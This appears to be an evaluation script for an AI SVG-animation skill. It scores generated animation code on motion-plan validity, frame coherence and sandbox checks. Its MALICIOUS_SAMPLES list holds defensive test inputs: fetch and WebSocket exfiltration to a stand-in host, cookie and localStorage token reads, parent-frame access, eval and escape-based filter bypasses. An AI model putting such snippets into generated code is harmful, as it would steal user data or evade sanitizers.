#!/usr/bin/env python3
"""End-to-end coherent animation benchmark for `skills/svg-animator` (#135).

Evaluates >= 10 plates (`skills/svg-animator/evals/cases.jsonl`) across:
1. Structured motion-plan validity (`plan` in fixed 9-motion vocabulary, matches `expected_motions`, never plans
   active geometric motion on `label`/`annotation`/`arrow`/`backdrop` parts).
2. Acorn AST + static safety screen + 16 malicious sample blocks (`16/16`).
3. `0.1 s` fake-clock coherence check (`verify_animations_local_node` with `strict_coherence=True` + `plan`),
   verifying whole-drawing immobility, label/arrow immobility, planned-parts-only motion, bbox margin,
   anti-shaking flip limits, and seamless `4.0 s` loop (`first frame ≈ last frame`).
4. Batched warm Google DeepMind Managed-Agent sandbox verification (`verify_animations_batch`).

Reports pass rate (target >= 90 %) and time per plate (p50, mean, amortised sandbox ms).

Usage (from repo root; loads `.env` without ever printing secret values):
    apps/api/.venv/bin/python skills/svg-animator/evals/run_eval.py
    apps/api/.venv/bin/python skills/svg-animator/evals/run_eval.py --skip-remote-sandbox
"""
from __future__ import annotations

import argparse
import asyncio
import os
import statistics
import sys
import time
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "apps" / "api"))

from app.core.config import Settings  # noqa: E402
from app.models.animate import MOTION_VOCABULARY, AnimateRequest, MotionPlanItem  # noqa: E402
from app.routers.animate import (  # noqa: E402
    AnimationCheckItem,
    animate_drawing,
    screen_animation_code,
    verify_animations_batch,
    verify_animations_local_node,
)
from app.services.gemini import sandbox as gemini_sandbox  # noqa: E402
from app.skills.eval import load_eval_cases, percentile  # noqa: E402

MALICIOUS_SAMPLES: tuple[tuple[str, str], ...] = (
    ("fetch_exfil", 'api.loop(() => { fetch("https://evil.example/leak"); });'),
    ("xhr_exfil", "const r = new XMLHttpRequest(); api.loop(() => {});"),
    ("websocket_exfil", 'const ws = new WebSocket("wss://evil.example"); api.loop(() => {});'),
    ("parent_access", 'window.parent.postMessage({ steal: true }, "*"); api.loop(() => {});'),
    ("bare_parent_access", "const p = parent.location; api.loop(() => {});"),
    ("top_frame_access", "const t = top.document; api.loop(() => {});"),
    ("eval_call", 'eval("alert(1)"); api.loop(() => {});'),
    ("function_ctor", 'const fn = new Function("return 1"); api.loop(() => {});'),
    ("template_expr_bypass", "const s = `${fetch('x')}`; api.loop(() => {});"),
    ("unicode_escape_bypass", "const x = \\u0065val('1'); api.loop(() => {});"),
    ("bracket_string_bypass", 'const f = svg["constructor"]; api.loop(() => {});'),
    ("local_storage", 'const k = localStorage.getItem("token"); api.loop(() => {});'),
    ("session_storage", 'sessionStorage.setItem("k", "v"); api.loop(() => {});'),
    ("indexed_db", 'indexedDB.open("db"); api.loop(() => {});'),
    ("cookie_read", "const c = document.cookie; api.loop(() => {});"),
    ("endless_while", "while (true) {} api.loop(() => {});"),
)


def _load_dotenv_if_needed(dotenv_path: Path) -> None:
    if not dotenv_path.exists():
        return
    for raw in dotenv_path.read_text(encoding="utf-8").splitlines():
        line = raw.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        key, val = line.split("=", 1)
        k = key.strip()
        v = val.strip().strip("'\"")
        if k and v and k not in os.environ:
            os.environ[k] = v


def _verify_malicious_samples_blocked() -> tuple[bool, list[str]]:
    failures: list[str] = []
    for label, sample in MALICIOUS_SAMPLES:
        reason = screen_animation_code(sample)
        if reason is None:
            failures.append(f"{label}: expected screen_animation_code() to block sample")
    return len(failures) == 0, failures


def _check_plan_expectations(
    plan: list[MotionPlanItem],
    *,
    expected_motions: list[str],
    parts_by_key: dict[str, str],
) -> str | None:
    if not plan:
        return "Model returned an empty motion plan."
    active = [it for it in plan if it.motion not in ("none", "draw-on")]
    if not active:
        return "Motion plan has no active motion items."
    for it in plan:
        if it.motion not in MOTION_VOCABULARY:
            return f"Invalid motion {it.motion!r} outside fixed vocabulary."
        pk = it.part_key.strip().lower()
        if pk in ("all", "root", "api.root"):
            return f"Forbidden whole-drawing target {it.part_key!r} in motion plan."
        role = parts_by_key.get(pk)
        if it.motion not in ("none", "draw-on") and role in ("label", "annotation", "arrow", "backdrop"):
            return f"Motion plan attempts to animate non-movable {role} part {it.part_key!r}."
    if expected_motions:
        used_motions = {it.motion for it in active}
        if not (used_motions & set(expected_motions)):
            return (
                f"Expected at least one motion in {expected_motions}, "
                f"but plan used {sorted(used_motions)}."
            )
    return None


async def _run_eval(skip_remote_sandbox: bool = False, concurrency: int = 4) -> int:
    os.environ.setdefault("ANIM_LOCAL_SAMPLER", "1")
    _load_dotenv_if_needed(REPO_ROOT / ".env")
    if not (os.environ.get("GEMINI_API_KEY") or "").strip():
        print("Missing GEMINI_API_KEY in environment / .env.", file=sys.stderr)
        return 2

    malicious_ok, malicious_failures = _verify_malicious_samples_blocked()
    if not malicious_ok:
        for f in malicious_failures:
            print(f"SECURITY FAIL: {f}", file=sys.stderr)
        return 1

    cases = load_eval_cases("svg-animator")
    assert len(cases) >= 10, f"Expected >= 10 eval plates, found {len(cases)}"
    sem = asyncio.Semaphore(max(1, concurrency))
    local_only_settings = Settings(_env_file=(), FLAG_REMOTE_SANDBOX=False)

    async def _generate_case(case: dict[str, Any]) -> dict[str, Any]:
        cid = str(case["id"])
        raw_in = case["input"]
        checks = case.get("checks") or {}
        expected_motions = list(checks.get("expected_motions") or [])
        must_not_contain = [str(tok).lower() for tok in (checks.get("must_not_contain") or [])]

        req = AnimateRequest.model_validate(raw_in)
        assert req.parts is not None and req.viewBox is not None
        parts_role_map = {
            (p.part_key or p.name.lower().replace(" ", "-")): (p.role or "part")
            for p in req.parts
        }

        async with sem:
            t0 = time.perf_counter()
            try:
                resp = await animate_drawing(
                    req,
                    parts=req.parts,
                    view_box=req.viewBox,
                    settings=local_only_settings,
                )
                gen_ms = resp.timings.gemini_ms

                async def _evaluate_candidate(cand_resp: Any) -> tuple[bool, str | None]:
                    code_lower = cand_resp.code.lower()
                    for forbidden_tok in must_not_contain:
                        if forbidden_tok in code_lower:
                            return False, f"Code contains forbidden token {forbidden_tok!r}."
                    plan_err = _check_plan_expectations(
                        list(cand_resp.plan),
                        expected_motions=expected_motions,
                        parts_by_key=parts_role_map,
                    )
                    if plan_err is not None:
                        return False, plan_err
                    local_out = (
                        await verify_animations_local_node(
                            [
                                AnimationCheckItem(
                                    id=cid,
                                    code=cand_resp.code,
                                    view_box=req.viewBox,
                                    parts=list(req.parts),
                                    plan=list(cand_resp.plan),
                                    strict_coherence=True,
                                )
                            ]
                        )
                    )[0]
                    return local_out.ok, local_out.error

                ok, err = await _evaluate_candidate(resp)
                # Reject -> regenerate once (`max_fixes = 1`) with exact verifier/plan critique!
                if not ok:
                    fix_req = AnimateRequest.model_validate(
                        {
                            **raw_in,
                            "previous": {
                                "code": resp.code,
                                "error": f"Coherence verifier rejected candidate: {err}",
                            },
                        }
                    )
                    resp = await animate_drawing(
                        fix_req,
                        parts=req.parts,
                        view_box=req.viewBox,
                        settings=local_only_settings,
                    )
                    gen_ms += resp.timings.gemini_ms
                    ok, err = await _evaluate_candidate(resp)

                wall_ms = round((time.perf_counter() - t0) * 1000)
                motions_str = ", ".join(
                    f"{it.part_key}:{it.motion}"
                    for it in resp.plan
                    if it.motion not in ("none", "draw-on")
                )
                return {
                    "id": cid,
                    "ok": ok,
                    "error": err,
                    "motions": motions_str,
                    "gemini_ms": gen_ms,
                    "wall_ms": wall_ms,
                    "lines": resp.lines,
                    "attempts": len(resp.timings.attempts),
                    "code": resp.code,
                    "plan": list(resp.plan),
                    "view_box": req.viewBox,
                    "parts": list(req.parts),
                }
            except Exception as exc:
                wall_ms = round((time.perf_counter() - t0) * 1000)
                return {
                    "id": cid,
                    "ok": False,
                    "error": str(exc)[:220],
                    "motions": "",
                    "gemini_ms": wall_ms,
                    "wall_ms": wall_ms,
                    "lines": 0,
                    "attempts": 1,
                    "code": "",
                    "plan": [],
                    "view_box": req.viewBox,
                    "parts": list(req.parts),
                }

    rows = await asyncio.gather(*(_generate_case(c) for c in cases))

    remote_batch_ms: int | None = None
    remote_amortised_ms: float | None = None
    cold_acquire_ms: int | None = None
    remote_pass_count: int | None = None

    valid_rows = [r for r in rows if r["code"]]
    if not skip_remote_sandbox and valid_rows:
        eval_lesson_id = f"eval-issue135-{int(time.time())}"
        try:
            lease = await gemini_sandbox.acquire(eval_lesson_id)
            cold_acquire_ms = lease.ms
            check_items = [
                AnimationCheckItem(
                    id=r["id"],
                    code=r["code"],
                    view_box=r["view_box"],
                    parts=r["parts"],
                    plan=r["plan"],
                    strict_coherence=True,
                )
                for r in valid_rows
            ]
            t_batch = time.perf_counter()
            remote_outcomes = await verify_animations_batch(check_items, lesson_id=eval_lesson_id)
            remote_batch_ms = round((time.perf_counter() - t_batch) * 1000)
            remote_amortised_ms = round(remote_batch_ms / len(check_items), 1)
            by_id = {o.id: o for o in remote_outcomes}
            for r in rows:
                ro = by_id.get(r["id"])
                if ro is not None:
                    r["remote_ok"] = ro.ok
                    if not ro.ok and r["ok"]:
                        r["ok"] = False
                        r["error"] = ro.error
            remote_pass_count = sum(1 for o in remote_outcomes if o.ok)
        finally:
            await gemini_sandbox.release(eval_lesson_id, include_base=True)

    gemini_latencies = [r["gemini_ms"] for r in rows]
    p50_ms = percentile(gemini_latencies, 50)
    p95_ms = percentile(gemini_latencies, 95)
    mean_ms = round(statistics.mean(gemini_latencies))
    passed = sum(1 for r in rows if r["ok"])
    pass_rate_pct = round((passed / len(rows)) * 100, 1)

    print("| Plate | Planned Motions | Lines | Gemini (ms) | Coherence (0.1s) | Remote Sandbox | Status |")
    print("|---|---|---:|---:|---|---|---|")
    for r in rows:
        rem_col = (
            "skip"
            if skip_remote_sandbox
            else ("ok" if r.get("remote_ok") else f"fail ({r.get('error')})")
        )
        loc_col = "ok" if r["ok"] else f"fail ({r.get('error')})"
        status_col = "PASS" if r["ok"] else "FAIL"
        print(
            f"| `{r['id']}` | `{r['motions'][:58]}` | {r['lines']} | {r['gemini_ms']} | "
            f"{loc_col} | {rem_col} | {status_col} |"
        )
    print()
    print(
        f"Coherent plate evals: {passed}/{len(rows)} passed ({pass_rate_pct}%, target >= 90.0%) · "
        f"time/plate: p50={p50_ms} ms ({p50_ms / 1000:.2f} s) · "
        f"mean={mean_ms} ms ({mean_ms / 1000:.2f} s) · p95={p95_ms} ms"
    )
    print(f"Malicious samples blocked: {len(MALICIOUS_SAMPLES)}/{len(MALICIOUS_SAMPLES)} (PASS)")
    if remote_batch_ms is not None and remote_amortised_ms is not None:
        print(
            f"Warm Google DeepMind sandbox batch ({len(valid_rows)} plates in 1 run): "
            f"acquire={cold_acquire_ms} ms · batch_run={remote_batch_ms} ms · "
            f"amortised={remote_amortised_ms} ms/plate ({remote_amortised_ms / 1000:.2f} s, target < 3.00 s) · "
            f"remote_verified={remote_pass_count}/{len(valid_rows)}"
        )

    meets_criteria = (
        (passed / len(rows)) >= 0.90
        and p50_ms < 8000
        and malicious_ok
        and (skip_remote_sandbox or (remote_amortised_ms is not None and remote_amortised_ms < 3000))
    )
    return 0 if meets_criteria else 1


def main() -> int:
    parser = argparse.ArgumentParser(description="Evaluate coherent svg-animator skill, 0.1s verifier, and warm sandbox batch.")
    parser.add_argument("--skip-remote-sandbox", action="store_true", help="Skip remote v1beta sandbox batch call.")
    parser.add_argument("--concurrency", type=int, default=4, help="Gemini call concurrency (default: 4).")
    args = parser.parse_args()
    return asyncio.run(_run_eval(skip_remote_sandbox=args.skip_remote_sandbox, concurrency=args.concurrency))


if __name__ == "__main__":
    raise SystemExit(main())
